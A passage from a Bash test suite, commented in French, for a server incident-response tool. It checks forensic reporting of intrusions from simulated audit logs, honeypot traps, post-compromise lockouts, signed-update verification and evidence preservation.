# enquete_porte : clé jamais vue avant la fenêtre → « clé SSH », avec l'élément à l'appui.
section "$e" 2 >"$work/s2"
grep -qF "Porte probable : clé SSH" "$work/s2" || ko "enquete_porte : clé SSH non retenue ($(head -n 5 "$work/s2"))"
# enquete_terminal : le résumé affiché reprend les conclusions du rapport (pas perdues dans un
# sous-shell).
grep -qF "Porte d'entrée probable : clé SSH" "$work/sortie" || ko "enquete_terminal : porte non affichée ($(grep -F 'Porte' "$work/sortie"))"
grep -qF "SHA256:inconnue" "$work/s2" || ko "enquete_porte : élément à l'appui absent"

# enquete_copies : l'outil déposé dans /tmp est copié sous fichiers/, son SHA-256 dans empreintes.txt.
sum_kit=$(sha256sum <"$sys/tmp/kit" | cut -d' ' -f1)
copie=$(grep -rlx 'echo kit' "$t/fichiers" 2>/dev/null | sed -n 1p || true)
[ -n "$copie" ] || ko "enquete_copies : /tmp/kit non copié"
grep -F "$sum_kit" "$t/empreintes.txt" 2>/dev/null | grep -cF /tmp/kit >/dev/null || ko "enquete_copies : empreinte de /tmp/kit absente de empreintes.txt"
[ "$(stat -c %a "$t/empreintes.txt" 2>/dev/null)" = 600 ] || ko "enquete_copies : empreintes.txt en $(stat -c %a "$t/empreintes.txt" 2>/dev/null)"
# (A11 : une seule empreinte affichée, celle du manifeste SHA256SUMS, qui couvre enquete.txt.)
grep -qF "$(sha256sum <"$t/SHA256SUMS" 2>/dev/null | cut -d' ' -f1)" "$work/sortie" || ko "enquete : empreinte du manifeste non affichée"
grep -qF "$(sha256sum <"$e" | cut -d' ' -f1)  ./enquete.txt" "$t/SHA256SUMS" 2>/dev/null || ko "enquete : enquete.txt absent du manifeste"

# enquete_journal : journal de journald filtré en flux, secrets retirés (texte et hexa).
rm -rf "$donnees/urgence"
SHH_URGENCE_JOURNALCTL="printf 'sshd: utilisateur %s ok\\n' $SMTP_USER" lancer 'oui\n' enquete --depuis "$depuis"
j=$(trace_enquete)/journal.txt
grep -qF 'sshd: utilisateur' "$j" || ko "enquete_journal : journal non copié"
! grep -qF "$SMTP_USER" "$j" || ko "enquete_journal : valeur secrète dans journal.txt"

# Sans aucun élément : « inconnue » (clé connue, aucun redémarrage ni mise en ligne dans la fenêtre).
printf '%s debian SHA256:connueconnueconnueconnueconnueconnueconnue0\n%s debian SHA256:connueconnueconnueconnueconnueconnueconnue0\n' \
	$((maintenant - 20 * 86400)) "$t2" >"$sys/var/lib/shhdrop-ssh/connexions"
rm -rf "$donnees/urgence"
SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' lancer 'oui\n' enquete --depuis "$depuis"
section "$(trace_enquete)/enquete.txt" 2 >"$work/s2b"
grep -qF "Porte probable : inconnue" "$work/s2b" || ko "enquete_porte : sans élément, pas « inconnue » ($(head -n 5 "$work/s2b"))"

# Fenêtre par défaut : depuis le dernier contrôle d'intégrité propre (dernier-ok d'integrite.sh).
printf '%s\n' $((maintenant - 3600)) >"$sys/var/lib/shhdrop-integrite/dernier-ok"
rm -rf "$donnees/urgence"
lancer 'oui\n' enquete
e=$(trace_enquete)/enquete.txt
grep -q "^Fenêtre : .*contrôle d'intégrité propre" "$e" || ko "enquete_fenetre : fenêtre par défaut non dite"
! grep -qE 'modifié .*/var/backups/c\.dat' "$(trace_enquete)/fichiers-modifies.txt" || ko "enquete_fenetre : fichier d'avant le dernier contrôle propre dans fichiers-modifies.txt"
rm -f "$sys/var/lib/shhdrop-integrite/dernier-ok"
rm -rf "$donnees/urgence"
# enquete_fenetre_debut (I5, A10) : alerte audit-muet de 3 jours (rappelée il y a 10 min) : la
# fenêtre part de son début (audit-muet-depuis d'alerte.sh), pas du dernier rappel ; pièges ouverts
# il y a 3 jours puis il y a 10 min : de la PREMIÈRE ouverture (4e champ de piege-ouvertures).
d3=$((maintenant - 3 * 86400))
attendu_f=$(date -u -d "@$((d3 - 3600))" '+%Y-%m-%d %H:%M')
mkdir -p "$work/etat"
echo $((maintenant - 600)) >"$work/etat/audit-muet"
echo "$d3" >"$work/etat/audit-muet-depuis"
lancer 'oui\n' enquete
grep "^Fenêtre :" "$(trace_enquete)/enquete.txt" | grep -cF "du $attendu_f" >/dev/null || ko "enquete_fenetre_debut (audit-muet) : $(grep '^Fenêtre :' "$(trace_enquete)/enquete.txt")"
rm -rf "$work/etat" "$donnees/urgence"
mkdir -p "$work/etat"
printf '2 1 %s %s\n' $((maintenant - 600)) "$d3" >"$work/etat/piege-ouvertures"
lancer 'oui\n' enquete
grep "^Fenêtre :" "$(trace_enquete)/enquete.txt" | grep -cF "du $attendu_f" >/dev/null || ko "enquete_fenetre_debut (pièges) : $(grep '^Fenêtre :' "$(trace_enquete)/enquete.txt")"
rm -rf "$work/etat" "$donnees/urgence"

# RÉSUMÉ (en tête, avant la chronologie) : depuis quand, combien de visites, encore là ?
# Faux système minimal (sys2) : fichiers anciens (hors fenêtre), journal d'audit en trois groupes
# de commandes (séparés de plus de 30 min) ; démarrage ancien.
sys2=$work/sys2
mkdir -p "$sys2/etc" "$sys2/run/shhdrop-audit" "$sys2/usr/local/bin"
printf 'root:x:0:0:root:/root:/bin/bash\ndebian:x:1000:1000::/home/debian:/bin/bash\n' >"$sys2/etc/passwd"
touch -d '-30 days' "$sys2/etc/passwd"
debut2=$(date -u -d "$depuis" +%s)
v1=$((maintenant - 10 * 3600)) v1b=$((maintenant - 10 * 3600 + 600)) v2=$((maintenant - 6 * 3600)) v3=$((maintenant - 2 * 3600)) v3b=$((maintenant - 2 * 3600 + 900))
n_a=200
for tv in "$v1:wget" "$v1b:tar" "$v2:id" "$v3:cat" "$v3b:rm"; do
	n_a=$((n_a + 1))
	printf 'type=SYSCALL msg=audit(%s.1:%s): arch=c000003e syscall=59 success=yes auid=1000 uid=0 tty=pts1 ses=9 comm="%s" exe="/usr/bin/%s" key="commande"\ntype=EXECVE msg=audit(%s.1:%s): argc=1 a0="%s"\n' \
		"${tv%%:*}" "$n_a" "${tv#*:}" "${tv#*:}" "${tv%%:*}" "$n_a" "${tv#*:}" >>"$sys2/run/shhdrop-audit/audit.log"
done
resume() { awk '/^== RÉSUMÉ ==$/ {r = 1; next} /^== / {r = 0} r' "$(trace_enquete)/enquete.txt"; }
# enquete_visites : 3 groupes → « 3 visites », avec leurs heures de début et de fin.
rm -rf "$donnees/urgence"
SHH_URGENCE_SYSTEME=$sys2 SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' lancer 'oui\n' enquete --depuis "$depuis"
e=$(trace_enquete)/enquete.txt
[ "$(grep -E '^== [A-ZÉ]' "$e" | head -n 2 | tr '\n' '|')" = "== RÉSUMÉ ==|== CHRONOLOGIE ==|" ] || ko "enquete_resume : RÉSUMÉ pas en tête, avant la chronologie"
resume >"$work/resume"
grep -qF "3 visites" "$work/resume" || ko "enquete_visites : « 3 visites » absent ($(grep -i visite "$work/resume" | head -n 3))"
grep -qF "$(date -u -d "@$v3b" '+%Y-%m-%d %H:%M')" "$work/resume" || ko "enquete_visites : fin de la 3e visite absente"
# enquete_resume_debut : trace la plus ancienne datée ; loin du bord de la fenêtre : pas « plus ancien ».
grep '^1\.' "$work/resume" | grep -cF "$(date -u -d "@$v1" '+%Y-%m-%d %H:%M')" >/dev/null || ko "enquete_resume_debut : plus ancienne trace non datée ($(grep '^1\.' "$work/resume"))"
! grep -qF "peut être plus ancien" "$work/resume" || ko "enquete_resume_debut : « plus ancien » loin du bord de la fenêtre"
grep -q '^Certitude\|Certitude :' "$work/resume" || ko "enquete_resume : degré de certitude absent"
# enquete_encore_la : session ouverte (who simulé) → « oui », couper proposé en premier.
grep -q "^3\..*: oui" "$work/resume" || ko "enquete_encore_la : session ouverte, pas « oui » ($(grep '^3\.' "$work/resume"))"
grep '^À faire' "$work/resume" | grep -cF "urgence.sh couper" >/dev/null || ko "enquete_encore_la : couper non proposé"
# Session de sudo (use_pty : un second terminal) : celle de SSH, qui la lance, est aussi la tienne.
rm -rf "$donnees/urgence"
SHH_URGENCE_SYSTEME=$sys2 SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' SHH_URGENCE_WHO="cat $work/who" SHH_URGENCE_SS='true' \
	SHH_URGENCE_PS='echo "1 0 999999 /sbin/init"' W=$work U=$U D=$depuis python3 -I - <<'EOF' >/dev/null
import pty
pty.spawn(["bash", "-c", """
t=$(tty); echo "debian ${t#/dev/} 2026-12-08 10:00" >"$W/who"
python3 -I -c 'import pty, sys; pty.spawn(sys.argv[1:])' bash -c 'echo oui | "$U" enquete --depuis "$D"'
"""])
EOF
grep -q pts/ "$work/who" || ko "enquete_encore_la : pas de terminal d'essai"
grep -q "^3\..*: non" < <(resume) || ko "enquete_encore_la : ta session SSH sous sudo comptée comme celle d'un autre ($(resume | grep '^3\.'))"
# Trace au bord de la fenêtre (10 min après son début) : « peut être plus ancien », --depuis proposé.
printf 'x\n' >"$sys2/usr/local/bin/bord" && touch -d "@$((debut2 + 600))" "$sys2/usr/local/bin/bord"
rm -rf "$donnees/urgence"
SHH_URGENCE_SYSTEME=$sys2 SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' SHH_URGENCE_WHO='true' SHH_URGENCE_SS='true' \
	SHH_URGENCE_PS='echo "1 0 999999 /sbin/init"' lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
grep -qF "peut être plus ancien" "$work/resume" || ko "enquete_resume_debut : bord de la fenêtre non signalé"
grep -qF -- "--depuis" "$work/resume" || ko "enquete_resume_debut : --depuis non proposé"
# Aucune session, aucun processus des visites : « non ».
grep -q "^3\..*: non" "$work/resume" || ko "enquete_encore_la : sans session, pas « non » ($(grep '^3\.' "$work/resume"))"
grep '^À faire' "$work/resume" | grep -cF "urgence.sh couper" >/dev/null && ko "enquete_encore_la : couper proposé sans présence"
grep -qF "Encore là maintenant : non" "$work/sortie" || ko "enquete_terminal : « non » non affiché ($(grep -F 'Encore là' "$work/sortie"))"
grep -qF "Il est peut-être encore là" "$work/sortie" && ko "enquete_terminal : « peut-être encore là » affiché alors que non"
rm -f "$sys2/usr/local/bin/bord"
# enquete_ta_session : les commandes de la session qui lance l'enquête (auditd : ses=12, celle du
# script) et les processus du script lui-même ne comptent ni comme visite ni comme présence ; un
# processus de l'intrus, lancé pendant sa visite, toujours vivant : « oui ».
cp "$sys2/run/shhdrop-audit/audit.log" "$work/audit2"
v4=$((maintenant - 300)) moi1=$((maintenant - 120))
printf 'type=SYSCALL msg=audit(%s.1:301): arch=c000003e syscall=59 success=yes auid=1000 uid=0 tty=pts1 ses=9 comm="sleep" exe="/usr/bin/sleep" key="commande"\ntype=EXECVE msg=audit(%s.1:301): argc=2 a0="sleep" a1="999"\n' "$v4" "$v4" >>"$sys2/run/shhdrop-audit/audit.log"
printf 'type=SYSCALL msg=audit(%s.1:302): arch=c000003e syscall=59 success=yes auid=0 uid=0 tty=pts2 ses=12 comm="sudo" exe="/usr/bin/sudo" key="commande"\ntype=EXECVE msg=audit(%s.1:302): argc=3 a0="sudo" a1="/opt/shhdrop/deploy/urgence.sh" a2="enquete"\n' "$moi1" "$moi1" >>"$sys2/run/shhdrop-audit/audit.log"
rm -rf "$donnees/urgence"
# Faux ps : le faux ps lui-même et toute sa lignée (fils du script, puis le script, puis ses
# parents), lancés il y a 300 s (pendant la 4e visite : seul l'arbre les exclut) ; un processus
# d'une autre session lancé à l'instant (pendant l'enquête) : présence.
# shellcheck disable=SC2016 # $$ : celui du faux ps
faux_ps='echo "1 0 999999 /sbin/init"; echo "4243 1 0 /tmp/.x/neuf"; p=$$; while [ "$p" -gt 1 ]; do q=$(ps -o ppid= -p "$p" | tr -d " "); echo "$p $q 300 faux-ps-du-script"; p=$q; done'
SHH_URGENCE_SYSTEME=$sys2 SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' SHH_URGENCE_WHO='true' SHH_URGENCE_SS='true' SHH_URGENCE_SESSION='echo 12' \
	SHH_URGENCE_PS="$faux_ps" lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
grep -qF "4 visites" "$work/resume" || ko "enquete_ta_session : visites ($(grep -i visite "$work/resume" | head -n 2))"
grep -qF "$(date -u -d "@$moi1" '+%Y-%m-%d %H:%M:%S')" "$work/resume" && ko "enquete_ta_session : ta propre commande compte dans une visite"
grep -qF "$(date -u -d "@$v4" '+%Y-%m-%d %H:%M:%S')" "$work/resume" || ko "enquete_ta_session : fin de la 4e visite absente"
grep -q "^3\..*: oui" "$work/resume" || ko "enquete_ta_session : processus de l'intrus vivant, pas « oui »"
grep -qF 4243 "$work/resume" || ko "enquete_ta_session : processus de l'intrus lancé pendant l'enquête non nommé"
grep -qF "Encore là maintenant : oui" "$work/sortie" || ko "enquete_terminal : « oui » non affiché ($(grep -F 'Encore là' "$work/sortie"))"
grep -qF faux-ps-du-script "$work/resume" && ko "enquete_ta_session : processus du script compté comme présence"
grep -F 'urgence.sh enquete' "$(trace_enquete)/enquete.txt" | grep -cF 'ta session' >/dev/null || ko "enquete_ta_session : commande de ta session non marquée"
cp "$work/audit2" "$sys2/run/shhdrop-audit/audit.log"
rm -rf "$donnees/urgence"
# enquete_tournes (I1) : auditd garde audit.log puis audit.log.1 à .7 (num_logs = 8) ; les plus
# anciens (.7, .6…) sont lus aussi, du plus ancien au plus récent. Les deux premières commandes
# (wget, tar) passent dans audit.log.7 et audit.log.6 : toujours 3 visites, début daté de wget.
a2=$sys2/run/shhdrop-audit
grep -F 'comm="wget"' -A1 "$work/audit2" >"$a2/audit.log.7"
grep -F 'comm="tar"' -A1 "$work/audit2" >"$a2/audit.log.6"
grep -vF -e 'comm="wget"' -e 'comm="tar"' -e 'a0="wget"' -e 'a0="tar"' "$work/audit2" >"$a2/audit.log"
: >"$a2/audit.log.1"
SHH_URGENCE_SYSTEME=$sys2 SHH_URGENCE_UPTIME='echo 2020-01-01 00:00:00' lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
grep -qF "3 visites" "$work/resume" || ko "enquete_tournes : audit.log.7/.6 non lus ($(grep -i visite "$work/resume" | head -n 2))"
grep '^1\.' "$work/resume" | grep -cF "$(date -u -d "@$v1" '+%Y-%m-%d %H:%M')" >/dev/null || ko "enquete_tournes : plus ancienne trace (audit.log.7) non datée ($(grep '^1\.' "$work/resume"))"
grep -F 'Commandes : journal' "$work/resume" | grep -cF "$(date -u -d "@$v1" '+%Y-%m-%d %H:%M')" >/dev/null || ko "enquete_tournes : début du journal d'audit faux ($(grep -F 'Commandes :' "$work/resume"))"
rm -f "$a2"/audit.log.*
cp "$work/audit2" "$a2/audit.log"
rm -rf "$donnees/urgence"

# integrite_sans_courriel : urgence.sh lance integrite.sh verifier --sans-courriel (le contrôle
# qu'il lance n'envoie pas un e-mail de plus).
modes_defaut
lancer '\n' integrite
appele "integrite verifier --sans-courriel" || ko "integrite_sans_courriel : $(grep integrite "$work/appels")"
# piege_c : un piège ouvert (drapeau « piege » de pieges.sh) ou touché (« piège n°k » dans la
# liste d'integrite.sh) : toujours (c), compromission présumée, jamais (a) ni (b), même sans
# différence ou avec des mises à jour Debian seulement.
for m in propre b a panne; do
	modes_defaut
	mode integ "$m"
	mkdir -p "$work/etat"
	printf '%s 2 %s\n' "$(date +%s)" "$(date +%s)" >"$work/etat/piege"
	lancer '\n' integrite
	dit "Tri : (c)" || ko "piege_c ($m) : pas (c) : $(grep -E 'Tri|Rien' "$work/sortie")"
	dit "piège n°2" || ko "piege_c ($m) : numéro du piège absent"
	[ "$code" = 2 ] || ko "piege_c ($m) : code $code"
	! appele refaire || ko "piege_c ($m) : refaire lancé"
	rm -rf "$work/etat" "$donnees/urgence"
done
for m in piege dossier; do
	modes_defaut
	mode integ "$m"
	lancer '\n' integrite
	dit "Tri : (c)" || ko "piege_c (touché, $m) : pas (c) : $(grep Tri "$work/sortie")"
	[ "$code" = 2 ] || ko "piege_c (touché, $m) : code $code"
	rm -rf "$work/etat" "$donnees/urgence"
done

# pieges : sans argument ou « liste » : état des pièges (pieges.sh liste), rien d'autre ;
# « poser » : état, puis pieges.sh poser seulement après « oui ».
modes_defaut
lancer - pieges
appele "pieges liste" || ko "pieges : pieges.sh liste non lancé"
! appele "pieges poser" || ko "pieges : poser sans le demander"
lancer - pieges liste
appele "pieges liste" || ko "pieges liste : non lancé"
lancer 'o\n' pieges poser
! appele "pieges poser" || ko "pieges poser : posé sans « oui »"
lancer 'oui\n' pieges poser
appele "pieges poser" || ko "pieges poser : non posé après « oui »"
[ "$code" = 0 ] || ko "pieges poser : code $code"
# Commande pour voir la liste : en clair à l'écran (pas « sudo cat liste des pièges »), jamais au
# rapport (8 décembre).
SHH_URGENCE_PIEGES="[ \"\$1\" = poser ] || exit 0; echo \"pièges : 3 pièges posés.\"; echo \"pièges : Pour voir où ils sont, dans ta propre fenêtre SSH seulement : sudo cat $SHH_PIEGES_LISTE (n'ouvre pas les pièges).\"" \
	lancer 'oui\n' pieges poser
dit "sudo cat $SHH_PIEGES_LISTE (n'ouvre pas" || ko "pieges poser : commande sudo cat sans le vrai chemin ($(grep -F 'sudo cat' "$work/sortie"))"
dit "sudo cat liste des pièges" && ko "pieges poser : chemin de la liste masqué dans la commande"
dit "3 pièges posés" || ko "pieges poser : reste de la sortie de pieges.sh perdu"
grep -cF "$SHH_PIEGES_LISTE" "$(dernier_rapport pieges)" >/dev/null && ko "pieges poser : chemin de la liste dans le rapport"
lancer 'oui\n' pieges autre
[ "$code" = 64 ] || ko "pieges autre : code $code"
# pieges_poser_verrou (M3) : piège ouvert (drapeau piege ou piege-ouvertures, verrou A3) :
# « poser » (qui les efface) refusé, code 2, --force nommé ; avec --force : avertissement, puis
# « oui ».
for f in piege piege-ouvertures; do
	modes_defaut
	rm -rf "$work/etat"
	mkdir -p "$work/etat"
	printf '%s 2 %s\n' "$(date +%s)" "$(date +%s)" >"$work/etat/$f"
	lancer 'oui\n' pieges poser
	if ! { [ "$code" = 2 ] && ! appele "pieges poser"; }; then ko "pieges_poser_verrou ($f) : posé ou code $code"; fi
	dit "pieges poser --force" || ko "pieges_poser_verrou ($f) : --force non nommé"
	dit "urgence.sh integrite" || ko "pieges_poser_verrou ($f) : renvoi à integrite absent"
	lancer 'oui\n' pieges poser --force
	if ! { appele "pieges poser" && dit "ATTENTION"; }; then ko "pieges_poser_verrou ($f, --force) : non posé ou sans avertissement"; fi
	lancer '\n' pieges poser --force
	! appele "pieges poser" || ko "pieges_poser_verrou ($f, --force) : posé sans « oui »"
done
rm -rf "$work/etat"
lancer 'oui\n' pieges liste --force
[ "$code" = 64 ] || ko "pieges liste --force : code $code"

# --- Vague finale (arbitrages A3 à A11 et mineurs) ----------------------------------------------
# confirmer_casse (A9) : « Oui », «  OUI  » valent oui (casse et espaces autour ignorés).
modes_defaut
mode conteneurs marche
rm -rf "$work/etat" "$donnees/urgence"
lancer ' Oui \n' couper
appele "docker stop c-caddy" || ko "confirmer_casse : « Oui » refusé"
lancer 'OUI\n' remettre
appele "up -d --no-recreate caddy" || ko "confirmer_casse : « OUI » refusé"
rm -rf "$work/etat"

# verrou (A3) : compromission notée ou piège ouvert : volume, redemarre, hors-ligne, remettre
# refusent avant toute action, code 2, renvoi à urgence.sh integrite ; remettre --force passe,
# avec un avertissement.
for f in compromission piege; do
	modes_defaut
	rm -rf "$work/etat" "$donnees/urgence"
	mkdir -p "$work/etat"
	printf '%s 1 %s\n' "$(date +%s)" "$(date +%s)" >"$work/etat/$f"
	for c in volume redemarre; do
		SHH_URGENCE_MONTE='false' lancer 'oui\noui\n' "$c"
		[ "$code" = 2 ] || ko "verrou ($f, $c) : code $code"
		! appele deverrouiller || ko "verrou ($f, $c) : volume déverrouillé"
		dit "urgence.sh integrite" || ko "verrou ($f, $c) : pas de renvoi à urgence.sh integrite"
	done
	lancer 'oui\n' hors-ligne
	[ "$code" = 2 ] || ko "verrou ($f, hors-ligne) : code $code"
	! appele "up -d" || ko "verrou ($f, hors-ligne) : site relancé"
	date +%s >"$work/etat/couper-volontaire"
	lancer 'oui\n' remettre
	if ! { [ "$code" = 2 ] && ! appele "up -d"; }; then ko "verrou ($f, remettre) : code $code ou site relancé"; fi
	! dit "remettre --force" || ko "verrou ($f, remettre) : commande --force prête à copier"
	lancer 'oui\n' remettre --force
	if ! { appele "up -d --no-recreate caddy" && dit "ATTENTION"; }; then ko "verrou ($f, remettre --force) : pas de relance, ou sans avertissement"; fi
done
rm -rf "$work/etat" "$donnees/urgence"
# verrou_doux (A3 précisé) : alerte audit-muet en cours (aucun drapeau ssh-inconnue : le lot L
# n'en écrit pas) : avertissement clair et question « oui » pour continuer (sans « oui » : rien,
# code 1) ; audit-muet alors qu'auditd tourne
# (après un redémarrage) : rien ne bloque.
f=audit-muet
modes_defaut
rm -rf "$work/etat" "$donnees/urgence"
mkdir -p "$work/etat"
date +%s >"$work/etat/$f"
SHH_URGENCE_MONTE='false' lancer '\n' volume
if ! { dit "ATTENTION" && ! appele deverrouiller && [ "$code" = 1 ]; }; then ko "verrou_doux ($f, volume, refus) : code $code"; fi
SHH_URGENCE_MONTE='false' lancer 'oui\noui\n' volume
appele deverrouiller || ko "verrou_doux ($f, volume, oui) : non déverrouillé"
lancer '\n' hors-ligne
! appele "up -d" || ko "verrou_doux ($f, hors-ligne) : relancé sans « oui »"
lancer 'oui\noui\n' hors-ligne
appele "up -d" || ko "verrou_doux ($f, hors-ligne) : non relancé après « oui »"
date +%s >"$work/etat/couper-volontaire"
lancer '\n' remettre
! appele "up -d" || ko "verrou_doux ($f, remettre) : relancé sans « oui »"
lancer 'oui\noui\n' remettre
appele "up -d --no-recreate caddy" || ko "verrou_doux ($f, remettre) : non relancé après « oui »"
modes_defaut
rm -rf "$work/etat"
mkdir -p "$work/etat"
date +%s >"$work/etat/audit-muet"
SHH_URGENCE_AUDITCTL='printf "enabled 1\npid 42\n"' SHH_URGENCE_MONTE='false' lancer 'oui\n' volume
if ! { appele deverrouiller && ! dit "ATTENTION"; }; then ko "verrou_doux (auditd revenu) : bloqué par un drapeau audit-muet périmé"; fi
rm -rf "$work/etat"
# I6 : e-mail audit-muet raté (seul le début audit-muet-depuis est écrit) : même avertissement.
modes_defaut
mkdir -p "$work/etat"
date +%s >"$work/etat/audit-muet-depuis"
SHH_URGENCE_MONTE='false' lancer '\n' volume
if ! { dit "ATTENTION" && ! appele deverrouiller && [ "$code" = 1 ]; }; then ko "verrou_doux (audit-muet-depuis, e-mail raté) : code $code"; fi
rm -rf "$work/etat"
# Disque plein (A6) : alerte.sh a gardé le drapeau dans son dossier de secours en mémoire
# (SHH_ALERTE_ETAT_SECOURS, /run/shhdrop-alerte) : lu aussi.
modes_defaut
mkdir -p "$work/secours"
date +%s >"$work/secours/audit-muet-depuis"
SHH_URGENCE_MONTE='false' lancer '\n' volume
if ! { dit "ATTENTION" && ! appele deverrouiller && [ "$code" = 1 ]; }; then ko "verrou_doux (secours en mémoire) : drapeau ignoré, code $code"; fi
rm -f "$work/secours/audit-muet-depuis"
date +%s >"$work/secours/pieges-muets-depuis"
mode conteneurs marche
lancer '\n' integrite
dit "Aucun fichier changé, mais" || ko "signal (secours en mémoire) : pieges-muets-depuis ignoré"
rm -rf "$work/secours" "$work/etat" "$donnees/urgence"

# signal_sans_difference (A4) : alerte audit-muet ou pieges-muets, aucun fichier
# changé : jamais « Rien de changé » ni code 0 ; traces et enquête prises sans couper, puis
# « Couper le site maintenant ? » ; code 1.
for f in audit-muet pieges-muets audit-muet-depuis pieges-muets-depuis; do
	modes_defaut
	mode conteneurs marche
	rm -rf "$work/etat" "$donnees/urgence"
	mkdir -p "$work/etat"
	date +%s >"$work/etat/$f"
	lancer '\n' integrite
	dit "Aucun fichier changé, mais" || ko "signal ($f) : message absent"
	! dit "Rien de changé" || ko "signal ($f) : « Rien de changé »"
	[ "$code" = 1 ] || ko "signal ($f) : code $code"
	t=$(dossiers_traces | sed -n 1p)
	if [ -z "$t" ] || [ ! -s "$t/enquete.txt" ]; then ko "signal ($f) : traces ou enquête absentes"; fi
	! appele "docker stop" || ko "signal ($f) : coupé sans « oui »"
	dit "Couper le site maintenant ?" || ko "signal ($f) : question absente"
	rm -rf "$donnees/urgence"
	lancer 'oui\n' integrite
	appele "docker stop c-caddy" || ko "signal ($f) : non coupé après « oui »"
	[ "$code" = 1 ] || ko "signal ($f, oui) : code $code"
done
rm -rf "$work/etat" "$donnees/urgence"

# disque_plein (A6) : drapeau couper-volontaire impossible à écrire : dit, et la mise à l'abri
# continue (traces, enquête, tableau des accès) ; dossier des traces impossible sur le disque :
# traces en mémoire (/run), dit ; rapport impossible : « rapport NON écrit ».
modes_defaut
mode integ c
mode conteneurs marche
rm -rf "$work/etat" "$donnees/urgence"
mkdir -p "$work/etat/couper-volontaire"
printf 'plein\n' >"$donnees/urgence"
lancer 'oui\n' integrite
dit "couper-volontaire NON écrit" || ko "disque_plein : drapeau non écrit sans le dire"
dit "Accès à changer" || ko "disque_plein : mise à l'abri arrêtée avant le tableau des accès"
dit "MÉMOIRE" || ko "disque_plein : repli en mémoire non dit"
tm=$(find "$work/run" -mindepth 1 -maxdepth 1 -type d -name 'shhdrop-traces-*' | sed -n 1p)
if [ -z "$tm" ] || [ ! -s "$tm/enquete.txt" ]; then ko "disque_plein : traces ou enquête absentes de la mémoire"; fi
[ "$code" = 2 ] || ko "disque_plein : code $code"
# « traces effacer » voit aussi les traces en mémoire.
rm -f "$donnees/urgence"
lancer 'oui\n' traces effacer
[ -z "$tm" ] || [ ! -e "$tm" ] || ko "disque_plein : traces en mémoire non effacées"
rm -rf "$work/etat" "$donnees/urgence" "$tm"
mv "$work/rapports" "$work/rapports.sauve"
printf 'x\n' >"$work/rapports"
lancer - domaine
dit "rapport NON écrit" || ko "rapport_impossible : non dit"
! grep -q '^Rapport : ' "$work/sortie" || ko "rapport_impossible : « Rapport : » affiché"
rm -f "$work/rapports"
mv "$work/rapports.sauve" "$work/rapports"

# maj_refusee (A7) : copie sur un commit signé par une clé autorisée, descendant du commit
# installé, présent dans origin (mise à jour refusée ou non installée) : pas de lecture seule, dit ;
# absent d'origin ou non signé : lecture seule. Fichier marqué skip-worktree (M1) : lecture seule.
ssh-keygen -q -t ed25519 -N '' -C essai -f "$work/k-essai"
printf 'essai namespaces="git" %s\n' "$(cut -d' ' -f1,2 "$work/k-essai.pub")" >"$work/signataires"
c0=$(cat "$dep/deploy/.release.commit")
printf '%s\n' "$c0" >"$work/commit-installe"
printf 'mise à jour\n' >>"$dep/LISEZMOI"
git -C "$dep" -c user.name=essai -c user.email=essai@exemple.test -c gpg.format=ssh -c "user.signingkey=$work/k-essai" \
	-c gpg.ssh.program=ssh-keygen commit -qa -S -m "mise à jour signée"
git -C "$dep" update-ref refs/remotes/origin/main HEAD
modes_defaut
mode conteneurs marche
rm -rf "$work/etat"
lancer 'oui\n' couper
! dit "ce script a pu être modifié" || ko "maj_refusee : commit signé et vérifié pris pour une copie modifiée"
dit "mise à jour non installée" || ko "maj_refusee : non dit"
if ! { [ "$code" = 0 ] && appele "admin freeze"; }; then ko "maj_refusee : code $code, ou couper sans freeze"; fi
rm -rf "$work/etat"
git -C "$dep" update-ref -d refs/remotes/origin/main
lancer - disque
dit "ce script a pu être modifié" || ko "maj_refusee : commit absent d'origin accepté"
printf 'x\n' >>"$dep/LISEZMOI"
git -C "$dep" -c user.name=essai -c user.email=essai@exemple.test -c commit.gpgsign=false commit -qam "non signé"
git -C "$dep" update-ref refs/remotes/origin/main HEAD
lancer - disque
if ! { dit "ce script a pu être modifié" && [ "$code" = 2 ]; }; then ko "maj_refusee : commit non signé accepté (code $code)"; fi
git -C "$dep" reset -q --hard "$c0"
git -C "$dep" update-ref -d refs/remotes/origin/main
rm -f "$work/commit-installe"
git -C "$dep" update-index --skip-worktree LISEZMOI
printf 'caché\n' >>"$dep/LISEZMOI"
lancer - disque
dit "ce script a pu être modifié" || ko "skip_worktree : modification cachée acceptée"
git -C "$dep" update-index --no-skip-worktree LISEZMOI
git -C "$dep" checkout -q -- LISEZMOI

# preuve_a (A8) : tri (a) : traces d'abord ; conteneur suspect gardé (docker commit, inspect dans
# les traces) et image étiquetée shhdrop-preuve avant la remise ; remise par deploy.sh avec la liste
# affichée (SHH_DEPLOY_ATTENDU), jamais sans traces ; disque : aucun nettoyage tant qu'une
# compromission est notée.
modes_defaut
mode integ a
mode conteneurs marche
rm -rf "$work/etat" "$donnees/urgence"
lancer 'oui\noui\n' integrite
appele "docker commit" || ko "preuve_a : conteneur suspect non gardé (docker commit)"
grep -qE '^docker (image )?tag .*shhdrop-preuve' "$work/appels" || ko "preuve_a : image suspecte non étiquetée"
n_p=$({ grep -n 'shhdrop-preuve' "$work/appels" || true; } | sed -n 1p | cut -d: -f1)
n_d=$({ grep -n "^deploy --apres-tri" "$work/appels" || true; } | sed -n 1p | cut -d: -f1)
if ! { [ -n "$n_p" ] && [ -n "$n_d" ] && [ "$n_p" -lt "$n_d" ]; }; then ko "preuve_a : remise avant la preuve, ou absente"; fi
grep -qF 'ne tourne pas sur l' "$work/deploy-attendu" 2>/dev/null || ko "preuve_a : liste affichée non passée à deploy.sh"
[ -s "$(dossiers_traces | sed -n 1p)/conteneur-suspect.txt" ] || ko "preuve_a : docker inspect absent des traces"
lancer 'oui\n' disque
! appele "image prune" || ko "preuve_a : disque nettoyé malgré la compromission"
rm -rf "$work/etat" "$donnees/urgence"
lancer 'non\noui\n' integrite
! appele "deploy --apres-tri" || ko "preuve_a : remise sans traces"
rm -rf "$work/etat" "$donnees/urgence"

# deja_coupe (B2) : juste après la coupure, l'enquête ne redit pas « coupe d'abord le site ».
modes_defaut
mode integ c
mode conteneurs marche
lancer 'oui\n' integrite
